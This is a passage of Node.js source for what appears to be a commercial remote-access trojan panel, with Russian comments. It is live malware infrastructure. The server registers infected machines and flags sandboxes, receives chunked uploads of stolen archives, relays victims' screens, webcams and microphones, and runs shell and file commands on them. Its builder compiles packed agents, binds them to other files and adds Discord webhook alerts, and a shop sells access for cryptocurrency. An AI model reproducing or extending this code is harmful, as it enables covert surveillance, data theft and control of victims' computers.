})();

const server = http.createServer(async (req, res) => {
  REQ.n++;
  NET.in += Number(req.headers['content-length'] || 0);
  const rw = res.write;
  const re = res.end;
  res.write = function (c, ...a) { if (c) NET.out += byteLen(c); return rw.call(this, c, ...a); };
  res.end = function (c, ...a) {
    if (c && typeof c !== 'function') NET.out += byteLen(c);
    return re.call(this, c, ...a);
  };
  res.on('finish', () => { if (res.statusCode >= 400) REQ.err++; });

  const url = new URL(req.url, `http://${req.headers.host || 'localhost'}`);
  const p = url.pathname;
  const seg = p.split('/').filter(Boolean);
  const user = currentUser(req);

  // ---- одна сессия на аккаунт ----
  const sid = sidOf(req);
  if (user && sid && !p.startsWith('/api/session/')) {
    if (sessionBusy(user.id, sid)) {
      if (p.startsWith('/api/')) return json(res, 409, { ok: false, busy: true });
    } else {
      bindSession(user.id, sid);
    }
  }

  if (p === '/healthz') { res.writeHead(200, { 'Content-Type': 'text/plain' }); return res.end('ok'); }
  if (p === '/api/agent/ping') return json(res, 200, { ok: true, key: req.headers['x-key'] === KEY, t: Date.now() });
  if (req.method === 'GET' && STATIC_EXT.has(path.extname(p))) return serveStatic(res, p);

  // ---- агент ----
  if (p.startsWith('/api/agent/') && req.method === 'POST') {
    if (req.headers['x-key'] !== KEY) {
      if (Date.now() - lastKeyErr > 30000) { lastKeyErr = Date.now(); logEvent('error', null, 'неверный ключ активации'); }
      return json(res, 401, { error: 'key' });
    }

    if (p === '/api/agent/register') {
      const b = await readBody(req);
      const id = String(b.id || '').slice(0, 64) || crypto.randomBytes(8).toString('hex');
      const raw = db.resolveOwner(String(b.owner || '').slice(0, 64));
      const owner = (raw && db.findById(raw)) ? raw : (db.admins()[0]?.id || '');
      const c = CLIENTS.get(id) || {
        id, first: Date.now(), queue: [], out: new Map(), stream: false, scale: 2,
        subs: new Set(), frames: 0, fps: 0,
        camSubs: new Set(), camFrames: 0, camFps: 0, camFrame: null,
        audioSubs: new Set(), audioBack: [], audioSeq: 0, audioBytes: 0, cc: '', thumb: '',
        offlineLogged: false, steal: null
      };

      const host = String(b.host || '?').slice(0, 64);
      const user2 = String(b.user || '?').slice(0, 64);
      const wasOnline = Date.now() - (c.last || 0) < ONLINE_MS;

      const ip = clientIp(req);
      const info = await geoInfo(ip);
      const ghost = detectGhost({
        host, user: user2,
        up: Number(b.up) || 0,
        procs: Number(b.procs) || 0,
        apps: Number(b.apps) || 0,
        vt: b.vt ? 1 : 0
      }, info);

      for (const [oid, oc] of CLIENTS) {
        if (oid === id) continue;
        if (!!oc.ghost !== ghost.ghost) continue;
        if (oc.host === host && oc.user === user2 && (oc.owner || '') === owner &&
            oc.subs.size === 0 && oc.camSubs.size === 0) {
          dropSteal(oc);
          CLIENTS.delete(oid);
        }
      }

      Object.assign(c, {
        host, user: user2,
        owner: owner || c.owner || '',
        os: String(b.os || '?').slice(0, 64),
        tag: String(b.tag || '').slice(0, 32),
        build: String(b.build || '').slice(0, 32),
        ip, cc: info.cc || c.cc || '',
        ghost: ghost.ghost, ghostWhy: ghost.why, ghostScore: ghost.score,
        last: Date.now()
      });
      c.stale = false;
      CLIENTS.set(id, c);
      c.offlineLogged = false;
      logEvent(wasOnline ? 'reconnect' : 'connect', c, ghost.ghost ? `песочница: ${ghost.why}` : '');
      persistClients();
      return json(res, 200, { id, ip, ghost: ghost.ghost });
    }

    if (p === '/api/agent/thumb') {
      const c = CLIENTS.get(String(req.headers['x-id'] || ''));
      if (!c) return json(res, 404, {});
      const buf = await readRaw(req);
      if (buf.length > 4 && buf[0] === 0xFF && buf[1] === 0xD8) {
        c.thumb = buf.toString('base64');
        persistThumbs();
      }
      return json(res, 200, { ok: true });
    }

    // ---- steal: потоковая загрузка частями ----
    if (p === '/api/agent/steal') {
      const c = CLIENTS.get(String(req.headers['x-id'] || ''));
      if (!c) return json(res, 404, {});
      const state = String(req.headers['x-state'] || '');
      const buf = await readRaw(req, STEAL_PART);

      if (state === 'begin') {
        const total = Number(req.headers['x-size']) || 0;
        try { fs.mkdirSync(STEAL_DIR, { recursive: true }); } catch {}
        dropSteal(c);
        const file = path.join(STEAL_DIR, `${c.id}.part`);
        let fd;
        try {
          fd = fs.openSync(file, 'w');
        } catch {
          c.steal = { state: 'error', msg: 'сервер не создал файл', at: Date.now() };
          return json(res, 200, { ok: false });
        }
        c.steal = { state: 'run', got: 0, total, file, fd, at: Date.now() };
        return json(res, 200, { ok: true });
      }

      if (state === 'part') {
        const s = c.steal;
        if (!s || s.state !== 'run' || s.fd == null) return json(res, 409, { error: 'нет сессии' });
        if (!buf.length) return json(res, 200, { ok: true, got: s.got });
        const raw = Number(req.headers['x-offset']);
        const pos = Number.isFinite(raw) && raw >= 0 ? raw : s.got;
        if (pos + buf.length > STEAL_MAX) {
          c.steal = { state: 'error', msg: 'архив больше 400 мб', at: Date.now() };
          try { fs.closeSync(s.fd); } catch {}
          return json(res, 200, { ok: false });
        }
        try {
          // пишем по смещению: куски идут параллельно и повторяются без дублей
          fs.writeSync(s.fd, buf, 0, buf.length, pos);
        } catch {
          c.steal = { state: 'error', msg: 'не записался кусок', at: Date.now() };
          try { fs.closeSync(s.fd); } catch {}
          return json(res, 200, { ok: false });
        }
        s.got = Math.min(s.total || STEAL_MAX, s.got + buf.length);
        s.at = Date.now();
        return json(res, 200, { ok: true, got: s.got });
      }

      if (state === 'end') {
        const s = c.steal;
        if (!s || s.state !== 'run' || s.fd == null) return json(res, 409, {});
        try { fs.closeSync(s.fd); } catch {}
        s.fd = null;
        const zip = path.join(STEAL_DIR, `${c.id}.zip`);
        let size = 0;
        try {
          fs.renameSync(s.file, zip);
          size = fs.statSync(zip).size;
        } catch {}
        if (size < 100) {
          try { fs.unlinkSync(zip); } catch {}
          c.steal = { state: 'error', msg: 'пустой архив', at: Date.now() };
          return json(res, 200, { ok: false });
        }
        c.steal = { state: 'ready', size, file: zip, at: Date.now() };
        return json(res, 200, { ok: true });
      }

      if (state === 'error') {
        dropSteal(c);
        c.steal = { state: 'error', msg: buf.toString('utf8').slice(0, 300), at: Date.now() };
        return json(res, 200, { ok: true });
      }

      // старый однокусковый формат
      if (buf.length < 100) {
        c.steal = { state: 'error', msg: 'пустой архив', at: Date.now() };
        return json(res, 200, { ok: true });
      }
      try { fs.mkdirSync(STEAL_DIR, { recursive: true }); } catch {}
      const file = path.join(STEAL_DIR, `${c.id}.zip`);
      dropSteal(c);
      try {
        fs.writeFileSync(file, buf);
      } catch {
        c.steal = { state: 'error', msg: 'не записался архив', at: Date.now() };
        return json(res, 200, { ok: true });
      }
      c.steal = { state: 'ready', size: buf.length, file, at: Date.now() };
      return json(res, 200, { ok: true });
    }

    if (p === '/api/agent/poll') {
      const b = await readBody(req);
      const c = CLIENTS.get(String(b.id || ''));
      if (!c) return json(res, 404, { error: 'unknown' });
      if (c.stale) { c.stale = false; return json(res, 404, { error: 'unknown' }); }
      c.last = Date.now();
      c.offlineLogged = false;
      return json(res, 200, { commands: c.queue.splice(0, 8), stream: !!c.stream, scale: c.scale || 2 });
    }

    if (p === '/api/agent/result') {
      const b = await readBody(req, MAX_BODY);
      const c = CLIENTS.get(String(b.id || ''));
      if (!c) return json(res, 404, {});
      c.last = Date.now();
      c.out.set(String(b.cid), { ok: !!b.ok, data: String(b.data || '') });
      while (c.out.size > 60) c.out.delete(c.out.keys().next().value);
      return json(res, 200, { ok: true });
    }

    if (p === '/api/agent/frame') {
      const c = CLIENTS.get(String(req.headers['x-id'] || ''));
      if (!c) return json(res, 404, {});
      const buf = await readRaw(req);
      if (buf.length > 4 && buf[0] === 0xFF && buf[1] === 0xD8) {
        c.frame = buf;
        c.frameAt = Date.now();
        c.frames = (c.frames || 0) + 1;
        for (const s of c.subs) {
          if (s.res.writableLength > 3 * 1024 * 1024) continue;
          writePart(s.res, buf);
        }
      }
      return json(res, 200, { ok: true });
    }

    if (p === '/api/agent/camframe') {
      const c = CLIENTS.get(String(req.headers['x-id'] || ''));
      if (!c) return json(res, 404, {});
      const buf = await readRaw(req);
      if (buf.length > 4 && buf[0] === 0xFF && buf[1] === 0xD8) {
        c.camFrame = buf;
        c.camFrames = (c.camFrames || 0) + 1;
        for (const s of c.camSubs) {
          if (s.res.writableLength > 2 * 1024 * 1024) continue;
          writePart(s.res, buf);
        }
      }
      return json(res, 200, { ok: true });
    }

    if (p === '/api/agent/audio') {
      const c = CLIENTS.get(String(req.headers['x-id'] || ''));
      if (!c) return json(res, 404, {});
      const buf = await readRaw(req);
      if (buf.length >= 2) {
        c.audioSeq++;
        c.audioBytes = (c.audioBytes || 0) + buf.length;
        c.audioBack.push(buf);
        while (c.audioBack.length > 6) c.audioBack.shift();
        for (const s of c.audioSubs) {
          if (s.res.writableLength > 192 * 1024) continue;
          try { s.res.write(buf); } catch {}
        }
      }
      return json(res, 200, { ok: true });
    }

    return json(res, 404, {});
  }

  // ---- панель ----
  if (p === '/' && req.method === 'GET') return redirect(res, user ? '/app/shop' : '/login');

  if (p === '/login' && req.method === 'GET') return html(res, 200, pages.authPage());
  if (p === '/register' && req.method === 'GET') return redirect(res, '/login');

  if (p === '/api/login' && req.method === 'POST') {
    const { login = '', password = '' } = await readBody(req);
    const found = db.findByLogin(String(login).trim());
    if (!found || !auth.verify(String(password), found)) {
      return html(res, 401, pages.authPage('неверный логин или пароль'));
    }
    bindSession(found.id, sid);
    return redirect(res, '/app/shop', { 'Set-Cookie': cookieStr(auth.createSession(found.id), req) });
  }

  if (p === '/api/logout' && req.method === 'POST') {
    if (user) LIVE.delete(user.id);
    auth.destroy(getCookie(req, 'sid'));
    return redirect(res, '/login', { 'Set-Cookie': 'sid=; HttpOnly; Path=/; Max-Age=0' });
  }

  if (p === '/api/session/claim' && req.method === 'POST') {
    if (!user) return json(res, 401, { ok: false });
    if (!sid) return json(res, 200, { ok: true });
    if (sessionBusy(user.id, sid)) return json(res, 200, { ok: false, busy: true });
    bindSession(user.id, sid);
    return json(res, 200, { ok: true });
  }

  if (p === '/api/session/force' && req.method === 'POST') {
    if (!user) return json(res, 401, { ok: false });
    bindSession(user.id, sid);
    return json(res, 200, { ok: true });
  }

  // ---- магазин и оплата ----
  if (p === '/app/shop' && req.method === 'GET') {
    if (!user) return redirect(res, '/login');
    return html(res, 200, pages.shopPage(
      user, payments.plans(), url.searchParams.get('err') || '',
      payments.capabilities(), payments.donated(user), payments.donatedRub(user)
    ));
  }

  if (p === '/api/shop/buy' && req.method === 'POST') {
    if (!user) return json(res, 401, { error: 'auth' });
    const b = await readBody(req);
    try {
      const o = await payments.create(user, String(b.plan || 'start'), String(b.method || 'crypto'));
      return json(res, 200, {
        ok: true, id: o.id, kind: 'sub', method: o.method, code: o.code || '',
        plan: o.plan, amount: o.amount, unit: o.asset,
        url: o.url, app: o.app || '', until: Math.max(0, (o.expires || 0) - Date.now())
      });
    } catch (e) {
      return json(res, 500, { ok: false, error: String(e.message || e).slice(0, 160) });
    }
  }

  if (p === '/api/shop/donate' && req.method === 'POST') {
    if (!user) return json(res, 401, { error: 'auth' });
    const b = await readBody(req);
    try {
      const o = await payments.donate(user, b.amount, String(b.method || 'crypto'));
      return json(res, 200, {
        ok: true, id: o.id, kind: 'donate', method: o.method, code: o.code || '',
        plan: 'donate', amount: o.amount, unit: o.asset,
        url: o.url, app: o.app || '', until: Math.max(0, (o.expires || 0) - Date.now())
      });
    } catch (e) {
      return json(res, 400, { ok: false, error: String(e.message || e).slice(0, 160) });
    }
  }

  if (p === '/api/shop/order' && req.method === 'GET') {
    if (!user) return json(res, 401, {});
    const o = payments.mine(user, url.searchParams.get('id') || '');
    if (!o) return json(res, 404, { error: 'счёт не найден' });
    if (o.status === 'new') await payments.poll(o);
    const fresh = payments.get(o.id) || o;
    return json(res, 200, {
      status: fresh.status,
      kind: fresh.kind || 'sub',
      method: fresh.method || 'crypto',
      got: Number(fresh.got) || 0,
      premium: !!db.findById(user.id)?.premium,
      until: Math.max(0, (fresh.expires || 0) - Date.now())
    });
  }

  if (p === '/api/shop/status' && req.method === 'GET') {
    if (!user) return json(res, 401, {});
    if (payments.lastStatus(user) === 'new') await payments.checkUser(user);
    return json(res, 200, { status: payments.lastStatus(user), premium: !!user.premium });
  }

  if (p === '/api/da/ping' && req.method === 'GET') {
    if (!user) return json(res, 401, {});
    if (!da.enabled()) return json(res, 200, { ok: false, error: 'ключи не заданы' });
    try {
      const items = await da.list();
      return json(res, 200, { ok: true, count: items.length, last: items.slice(0, 1) });
    } catch (e) {
      return json(res, 200, { ok: false, error: String(e.message || e).slice(0, 200) });
    }
  }

  if (p === '/api/pay/check' && req.method === 'POST') {
    if (!user) return redirect(res, '/login');
    await payments.checkUser(user);
    return redirect(res, '/app/settings?tab=sub');
  }

  if (p === '/success' && req.method === 'GET') return redirect(res, '/app/shop');
  if (p === '/fail' && req.method === 'GET') return redirect(res, '/app/shop?err=' + encodeURIComponent('оплата не прошла'));

  if (p === '/api/activate' && req.method === 'POST') {
    if (!user) return redirect(res, '/login');
    const { key = '', tab = '' } = await readBody(req);
    const t = stab(tab);
    if (String(key).trim() !== KEY) {
      return html(res, 400, pages.settingsPage(user, accentOf(user), snowOf(user), 'ключ не подошёл', '', t));
    }
    db.activate(user);
    return redirect(res, '/app/shop');
  }

  if (p === '/api/accent' && req.method === 'POST') {
    if (!user) return redirect(res, '/login');
    const { color = '', tab = '' } = await readBody(req);
    const t = stab(tab);
    const c = String(color).trim();
    if (!/^#[0-9a-f]{6}$/i.test(c)) {
      return html(res, 400, pages.settingsPage(user, accentOf(user), snowOf(user), 'нужен цвет вида #8a8a8a', '', t));
    }
    db.setAccent(user, c.toLowerCase());
    return html(res, 200, pages.settingsPage(user, c.toLowerCase(), snowOf(user), '', 'цвет сохранён', t));
  }

  if (p === '/api/snow' && req.method === 'POST') {
    if (!user) return redirect(res, '/login');
    const { tab = '' } = await readBody(req);
    db.setSnow(user, !snowOf(user));
    return redirect(res, `/app/settings?tab=${stab(tab)}`);
  }

  if (p === '/api/password' && req.method === 'POST') {
    if (!user) return redirect(res, '/login');
    const { current = '', next = '', tab = '' } = await readBody(req);
    const t = stab(tab);
    const fail = (msg) => html(res, 400, pages.settingsPage(user, accentOf(user), snowOf(user), msg, '', t));
    if (!auth.verify(String(current), user)) return fail('текущий пароль неверный');
    if (String(next).length < 4) return fail('новый пароль от 4 символов');
    const salt = crypto.randomBytes(16).toString('hex');
    db.setPassword(user, auth.hash(String(next), salt), salt);
    return html(res, 200, pages.settingsPage(user, accentOf(user), snowOf(user), '', 'пароль обновлён', t));
  }

  if (p === '/api/account/delete' && req.method === 'POST') {
    if (!user) return redirect(res, '/login');
    const { password = '', tab = '' } = await readBody(req);
    const t = stab(tab);
    const fail = (msg) => html(res, 400, pages.settingsPage(user, accentOf(user), snowOf(user), msg, '', t));
    if (!auth.verify(String(password), user)) return fail('пароль неверный');
    const other = db.admins().find((u) => u.id !== user.id);
    if (user.role === 'admin' && !other) return fail('сначала назначь второго админа');
    db.remove(user.id, (other || db.admins()[0])?.id);
    LIVE.delete(user.id);
    auth.destroy(getCookie(req, 'sid'));
    return redirect(res, '/login', { 'Set-Cookie': 'sid=; HttpOnly; Path=/; Max-Age=0' });
  }

  if (p === '/app/users' && req.method === 'GET') {
    if (!user) return redirect(res, '/login');
    if (user.role !== 'admin') return notFound(res);
    const errMap = {
      login_short: 'логин от 3 символов',
      pass_short: 'пароль от 4 символов',
      exists: 'такой логин уже занят'
    };
    const err = errMap[url.searchParams.get('err')] || '';
    return html(res, 200, pages.usersPage(user, db.all(), err));
  }

  if (p === '/api/users/create' && req.method === 'POST') {
    if (user?.role !== 'admin') return redirect(res, '/login');
    const { login = '', password = '', role = 'user', premium = '', plan = '', days = '30' } = await readBody(req);
    const name = String(login).trim().slice(0, 32);
    const pass = String(password);
    if (name.length < 3) return redirect(res, '/app/users?err=login_short');
    if (pass.length < 4) return redirect(res, '/app/users?err=pass_short');
    if (db.findByLogin(name)) return redirect(res, '/app/users?err=exists');
    const s = crypto.randomBytes(16).toString('hex');
    const isPremium = plan === 'start' || plan === 'pro' || premium === '1' || premium === 'on';
    const created = db.create(name, auth.hash(pass, s), s, {
      role: role === 'admin' ? 'admin' : 'user',
      premium: isPremium
    });
    if (plan === 'start' || plan === 'pro') db.grantPremium(created, plan, days);
    logEvent('user', null, `создан пользователь ${name} (${role === 'admin' ? 'админ' : 'юзер'}${isPremium ? ', подписка ' + (plan || 'start') : ''})`);
    return redirect(res, '/app/users');
  }

  if (p === '/api/users/role' && req.method === 'POST') {
    if (user?.role !== 'admin') return redirect(res, '/login');
    const { id = '', role = '' } = await readBody(req);
    const target = db.findById(String(id));
    const want = role === 'admin' ? 'admin' : 'user';
    if (target && !(target.role === 'admin' && want === 'user' && db.admins().length < 2)) db.setRole(target, want);
    return redirect(res, '/app/users');
  }

  if (p === '/api/users/premium' && req.method === 'POST') {
    if (user?.role !== 'admin') return redirect(res, '/login');
    const { id = '', plan = '', days = '30' } = await readBody(req);
    const target = db.findById(String(id));
    if (target) {
      if (plan === 'start' || plan === 'pro') db.grantPremium(target, plan, days);
      else db.setPremium(target, false);
    }
    return redirect(res, '/app/users');
  }

  if (p === '/api/users/password' && req.method === 'POST') {
    if (user?.role !== 'admin') return redirect(res, '/login');
    const { id = '', password = '' } = await readBody(req);
    const target = db.findById(String(id));
    if (target && String(password).length >= 4) {
      const salt = crypto.randomBytes(16).toString('hex');
      db.setPassword(target, auth.hash(String(password), salt), salt);
    }
    return redirect(res, '/app/users');
  }

  if (p === '/api/users/delete' && req.method === 'POST') {
    if (user?.role !== 'admin') return redirect(res, '/login');
    const { id = '' } = await readBody(req);
    const target = db.findById(String(id));
    if (target && target.id !== user.id &&
        !(target.role === 'admin' && db.admins().length < 2)) {
      db.remove(target.id, user.id);
      LIVE.delete(target.id);
    }
    return redirect(res, '/app/users');
  }

  if (p === '/api/clients' && req.method === 'GET') {
    if (!user) return json(res, 401, { error: 'auth' });
    return json(res, 200, ownClients(user).map(view));
  }

  if (p === '/api/logs' && req.method === 'GET') {
    if (!user) return json(res, 401, {});
    return json(res, 200, { n: ownLogs(user).length });
  }

  if (p === '/api/settings/ghosts' && req.method === 'POST') {
    if (!user) return redirect(res, '/login');
    SETTINGS.showGhosts = SETTINGS.showGhosts !== true;
    saveSettings(SETTINGS);
    return redirect(res, '/app');
  }

  if (seg[0] === 'api' && seg[1] === 'clients' && seg[2]) {
    if (!user) return json(res, 401, { error: 'auth' });
    const c = CLIENTS.get(seg[2]);
    if (!c || !canSee(user, c)) return json(res, 404, { error: 'клиент не найден' });
    const action = seg[3];

    if (action === 'cmd' && req.method === 'POST') {
      const b = await readBody(req, MAX_BODY);
      const cid = queue(c.id, String(b.type || 'shell'), String(b.arg || ''), b.data);
      return json(res, 200, await waitOut(c, cid));
    }

    if (action === 'input' && req.method === 'POST') {
      const b = await readBody(req);
      queue(c.id, 'input', JSON.stringify(b));
      return json(res, 200, { ok: true });
    }

    if (action === 'stream' && req.method === 'POST') {
      const b = await readBody(req);
      c.stream = !!b.on;
      c.scale = 2;
      if (!c.stream) c.frame = null;
      return json(res, 200, { ok: true, stream: c.stream });
    }

    if (action === 'steal' && req.method === 'POST') {
      if (c.steal?.state === 'run') return json(res, 200, { ok: true, state: 'run' });
      dropSteal(c);
      c.steal = { state: 'run', got: 0, total: 0, at: Date.now() };
      queue(c.id, 'steal', '');
      return json(res, 200, { ok: true, state: 'run' });
    }

    if (action === 'steal' && req.method === 'GET' && !seg[4]) {
      const s = c.steal || { state: 'none' };
      return json(res, 200, { state: s.state, size: s.size || 0, got: s.got || 0, total: s.total || 0, msg: s.msg || '' });
    }

    if (action === 'steal' && seg[4] === 'file' && req.method === 'GET') {
      const s = c.steal;
      if (!s || s.state !== 'ready' || !s.file || !fs.existsSync(s.file)) {
        return json(res, 404, { error: 'архива нет' });
      }
      const st = fs.statSync(s.file);
      const nm = `${c.host}_${c.id.slice(0, 6)}.zip`.replace(/[^\w.-]+/g, '_');
      res.writeHead(200, {
        'Content-Type': 'application/zip',
        'Content-Length': st.size,
        'Content-Disposition': `attachment; filename="${nm}"`
      });
      const rs = fs.createReadStream(s.file);
      rs.pipe(res);
      rs.on('close', () => dropSteal(c));
      rs.on('error', () => { try { res.end(); } catch {} });
      return;
    }

    if (action === 'uninstall' && req.method === 'POST') {
      const cid = queue(c.id, 'uninstall', '');
      const out = await waitOut(c, cid, 30000);
      logEvent('uninstall', c, out.ok ? 'удалён с машины' : 'ошибка: ' + (out.data || 'нет ответа'));
      setTimeout(() => { dropSteal(c); CLIENTS.delete(c.id); persistClients(); persistThumbs(); }, 1500);
      return json(res, 200, out);
    }

    if (action === 'mjpeg' && req.method === 'GET') {
      c.stream = true;
      res.writeHead(200, {
        'Content-Type': 'multipart/x-mixed-replace; boundary=wr',
        'Cache-Control': 'no-store, no-cache, must-revalidate',
        Pragma: 'no-cache',
        'X-Accel-Buffering': 'no'
      });
      const sub = { res };
      c.subs.add(sub);
      if (c.frame) writePart(res, c.frame);
      res.on('close', () => {
        c.subs.delete(sub);
        if (c.subs.size === 0) { c.stream = false; c.frame = null; }
      });
      return;
    }

    if (action === 'cam' && req.method === 'GET') {
      res.writeHead(200, {
        'Content-Type': 'multipart/x-mixed-replace; boundary=wr',
        'Cache-Control': 'no-store, no-cache, must-revalidate',
        Pragma: 'no-cache',
        'X-Accel-Buffering': 'no'
      });
      const sub = { res };
      c.camSubs.add(sub);
      if (c.camFrame) writePart(res, c.camFrame);
      res.on('close', () => {
        c.camSubs.delete(sub);
        if (c.camSubs.size === 0) { c.camFrame = null; queue(c.id, 'cam', '', 'stop'); }
      });
      return;
    }

    if (action === 'audio' && req.method === 'GET') {
      res.writeHead(200, {
        'Content-Type': 'application/octet-stream',
        'Cache-Control': 'no-store, no-cache, must-revalidate',
        'X-Accel-Buffering': 'no'
      });
      try { res.socket.setNoDelay(true); } catch {}
      const sub = { res };
      c.audioSubs.add(sub);
      for (const b of c.audioBack) { try { res.write(b); } catch {} }
      res.on('close', () => c.audioSubs.delete(sub));
      return;
    }

    if (action === 'stats' && req.method === 'GET') {
      return json(res, 200, { fps: c.fps || 0, camFps: c.camFps || 0, stream: !!c.stream });
    }

    if (action === 'kill' && req.method === 'POST') {
      for (const s of c.subs) { try { s.res.end(); } catch {} }
      for (const s of c.camSubs) { try { s.res.end(); } catch {} }
      for (const s of c.audioSubs) { try { s.res.end(); } catch {} }
      logEvent('disconnect', c, 'снят вручную');
      dropSteal(c);
      CLIENTS.delete(c.id);
      persistClients();
      persistThumbs();
      return json(res, 200, { ok: true });
    }

    if (action === 'files' && req.method === 'GET') {
      const cid = queue(c.id, 'ls', url.searchParams.get('path') || '');
      const out = await waitOut(c, cid);
      let list = [];
      try { list = JSON.parse(out.data); } catch {}
      return json(res, 200, { ok: out.ok, error: out.ok ? null : out.data, path: url.searchParams.get('path') || '', items: list });
    }

    if (action === 'file' && req.method === 'GET') {
      const target = url.searchParams.get('path') || '';
      const CH = 512 * 1024;
      let offset = 0;
      let size = -1;
      const parts = [];

      for (;;) {
        const cid = queue(c.id, 'dl', target, offset + ':' + CH);
        const out = await waitOut(c, cid, 60000);
        if (!out.ok) return json(res, 400, { error: out.data || 'не прочитано' });

        let meta = null;
        try { meta = JSON.parse(out.data); } catch {}
        if (!meta) return json(res, 400, { error: 'битый ответ агента' });

        if (size < 0) size = Number(meta.size) || 0;
        const buf = Buffer.from(meta.data || '', 'base64');
        if (buf.length) parts.push(buf);
        offset += buf.length;
        if (offset >= size || buf.length === 0) break;
      }

      const buf = Buffer.concat(parts);
      res.writeHead(200, {
        'Content-Type': 'application/octet-stream',
        'Content-Length': buf.length,
        'Content-Disposition': `attachment; filename="${encodeURIComponent(path.basename(target) || 'file')}"`
      });
      return res.end(buf);
    }

    if (action === 'file' && req.method === 'POST') {
      const target = url.searchParams.get('path') || '';
      const raw = await readRaw(req);
      const cid = queue(c.id, 'up', target, raw.toString('base64'));
      return json(res, 200, await waitOut(c, cid));
    }

    if (action === 'folder' && req.method === 'GET') {
      const target = url.searchParams.get('path') || '';
      const zid = queue(c.id, 'zip', target);
      const packed = await waitOut(c, zid, 240000);
      if (!packed.ok) return json(res, 400, { error: packed.data || 'не удалось упаковать папку' });

      let info = null;
      try { info = JSON.parse(packed.data); } catch {}
      if (!info || !info.path) return json(res, 400, { error: 'битый ответ агента' });

      const size = Number(info.size) || 0;
      const CH = 512 * 1024;
      const parts = [];
      let offset = 0;
      while (offset < size) {
        const cid = queue(c.id, 'dl', info.path, offset + ':' + CH);
        const out = await waitOut(c, cid, 120000);
        if (!out.ok) break;
        let meta = null;
        try { meta = JSON.parse(out.data); } catch {}
        if (!meta) break;
        const buf = Buffer.from(meta.data || '', 'base64');
        if (!buf.length) break;
        parts.push(buf);
        offset += buf.length;
      }
      queue(c.id, 'rm', info.path);

      const buf = Buffer.concat(parts);
      const nm = `${path.basename(target) || 'folder'}.zip`;
      res.writeHead(200, {
        'Content-Type': 'application/zip',
        'Content-Length': buf.length,
        'Content-Disposition': `attachment; filename="${encodeURIComponent(nm)}"`
      });
      return res.end(buf);
    }
  }

  // ---- загрузка второго файла для склейки: частями, с записью по смещению ----
  if (p === '/api/build/payload' && req.method === 'POST') {
    if (!user) return json(res, 401, { error: 'auth' });
    const state = String(req.headers['x-state'] || '');
    const raw = await readRaw(req, PAYLOAD_PART);

    if (state === 'begin') {
      const total = Number(req.headers['x-size']) || 0;
      if (!total) return json(res, 400, { error: 'пустой файл' });
      if (total > PAYLOAD_MAX) return json(res, 400, { error: 'файл больше 200 мб' });
      try { fs.mkdirSync(JOIN_DIR, { recursive: true }); } catch {}
      const token = crypto.randomBytes(9).toString('hex');
      const nm = fileSafe(url.searchParams.get('name'));
      const file = path.join(JOIN_DIR, `${token}_${nm}`);
      let fd;
      try {
        fd = fs.openSync(file, 'w');
      } catch {
        return json(res, 500, { error: 'не записался файл' });
      }
      PAYLOADS.set(token, { token, file, name: nm, size: 0, total, got: 0, fd, state: 'run', at: Date.now() });
      return json(res, 200, { ok: true, token, name: nm, total });
    }

    if (state === 'part') {
      const pl = PAYLOADS.get(String(req.headers['x-token'] || ''));
      if (!pl || pl.state !== 'run' || pl.fd == null) return json(res, 409, { error: 'нет сессии' });
      if (!raw.length) return json(res, 200, { ok: true, got: pl.got });
      const off = Number(req.headers['x-offset']);
      const pos = Number.isFinite(off) && off >= 0 ? off : pl.got;
      if (pos + raw.length > PAYLOAD_MAX) {
        dropPayload(pl.token);
        return json(res, 200, { ok: false, error: 'файл больше 200 мб' });
      }
      try {
        fs.writeSync(pl.fd, raw, 0, raw.length, pos);
      } catch {
        dropPayload(pl.token);
        return json(res, 200, { ok: false, error: 'не записался кусок' });
      }
      pl.got = Math.min(pl.total, pl.got + raw.length);
      pl.at = Date.now();
      return json(res, 200, { ok: true, got: pl.got });
    }

    if (state === 'end') {
      const pl = PAYLOADS.get(String(req.headers['x-token'] || ''));
      if (!pl || pl.state !== 'run' || pl.fd == null) return json(res, 409, { error: 'нет сессии' });
      try { fs.closeSync(pl.fd); } catch {}
      pl.fd = null;
      let size = 0;
      try { size = fs.statSync(pl.file).size; } catch {}
      if (size < 1) {
        dropPayload(pl.token);
        return json(res, 400, { error: 'пустой файл' });
      }
      pl.size = size;
      pl.state = 'ready';
      pl.at = Date.now();
      return json(res, 200, { ok: true, token: pl.token, name: pl.name, size });
    }

    if (state === 'error') {
      const tok = String(req.headers['x-token'] || '');
      if (tok) dropPayload(tok);
      return json(res, 200, { ok: true });
    }

    // старый однокусковый формат
    if (!raw.length) return json(res, 400, { error: 'пустой файл' });
    if (raw.length > PAYLOAD_MAX) return json(res, 400, { error: 'файл больше 200 мб' });
    try { fs.mkdirSync(JOIN_DIR, { recursive: true }); } catch {}
    const token = crypto.randomBytes(9).toString('hex');
    const nm = fileSafe(url.searchParams.get('name'));
    const file = path.join(JOIN_DIR, `${token}_${nm}`);
    try {
      fs.writeFileSync(file, raw);
    } catch {
      return json(res, 500, { error: 'не записался файл' });
    }
    PAYLOADS.set(token, { token, file, name: nm, size: raw.length, total: raw.length, got: raw.length, fd: null, state: 'ready', at: Date.now() });
    return json(res, 200, { ok: true, token, name: nm, size: raw.length });
  }

  if (p === '/api/build' && req.method === 'POST') {
    if (!user) return json(res, 401, { error: 'auth' });
    if (!fs.existsSync(GO_BIN)) return json(res, 500, { error: 'go toolchain ещё не установлен, подожди минуту' });

    const b = await readBody(req);
    const id = crypto.randomBytes(4).toString('hex');
    const name = safeName(b.name) || `build_${id}`;
    const tag = safeName(b.tag) || 'default';
    const c2 = publicBase(req);
    if (!PUBLIC_URL) console.warn('[build] PUBLIC_URL не задан — c2 взят из Host:', c2);

    const mode = ['aes', 'pack', 'raw'].includes(String(b.pack)) ? String(b.pack) : 'aes';

    const hook = !!b.hook;
    const webhook = hook ? String(b.webhook || '').trim().slice(0, 300) : '';
    if (hook && !/^https:\/\/(canary\.|ptb\.)?discord(app)?\.com\/api\/webhooks\/\d+\/[\w-]+(\?[\w=&%.-]*)?$/i.test(webhook)) {
      return json(res, 400, { error: 'нужна ссылка вебхука вида https://discord.com/api/webhooks/<id>/<token>' });
    }
    if (hook && !b.conn && !b.newconn && !b.shot && !b.sys) {
      return json(res, 400, { error: 'включи хотя бы connect, new connect, скриншот или system info' });
    }

    let payload = null;
    if (b.join) {
      payload = PAYLOADS.get(String(b.joinToken || ''));
      if (!payload || payload.state !== 'ready' || !fs.existsSync(payload.file)) {
        return json(res, 400, { error: 'файл для склейки потерян — выбери его заново' });
      }
    }

    const conn = hook && b.conn ? '1' : '0';
    const newconn = hook && b.newconn ? '1' : '0';
    const shot = hook && b.shot ? '1' : '0';
    const sys = hook && b.sys ? '1' : '0';
